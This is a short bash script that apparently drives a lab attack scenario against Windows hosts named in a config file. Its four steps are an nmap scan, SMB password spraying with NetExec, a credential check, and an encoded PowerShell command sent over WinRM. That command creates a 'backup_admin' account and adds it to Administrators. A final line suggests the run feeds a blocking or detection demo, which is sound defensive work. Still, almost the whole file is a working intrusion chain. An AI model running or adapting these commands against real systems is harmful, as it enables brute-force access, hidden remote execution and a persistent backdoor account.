#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"
source ../lab.env 2>/dev/null || { echo "copy scenarios/lab.env.example to scenarios/lab.env"; exit 1; }
step() { printf '\n\033[1;33m[S4] %s\033[0m\n' "$*"; }

step "1/4 scan the victim subnet"
sudo nmap -sS -T4 --top-ports 200 "$VICTIM_NET" -oN /tmp/s4_scan.txt >/dev/null && grep -E "open|Nmap scan" /tmp/s4_scan.txt

step "2/4 SMB password guessing (the last password in the list is jdoe's)"
for i in 1 2; do nxc smb "$VICTIM_WIN" -u ../wordlists/users.txt -p ../wordlists/passwords.txt --continue-on-success; done

step "3/4 confirm the guessed credentials"
nxc smb "$VICTIM_WIN" -u jdoe -p "$JDOE_PASS"

step "4/4 encoded PowerShell over WinRM: create backup_admin and add it to Administrators"
PAYLOAD='net user backup_admin P@ssw0rd123! /add; net localgroup administrators backup_admin /add'
B64=$(printf '%s' "$PAYLOAD" | iconv -t UTF-16LE | base64 -w0)
nxc winrm "$VICTIM_WIN" -u jdoe -p "$JDOE_PASS" -x "powershell.exe -NoP -NonI -enc $B64"
echo; echo "Done. Re-run 'nxc smb $VICTIM_WIN -u jdoe -p ...' after approving the block to show it times out."
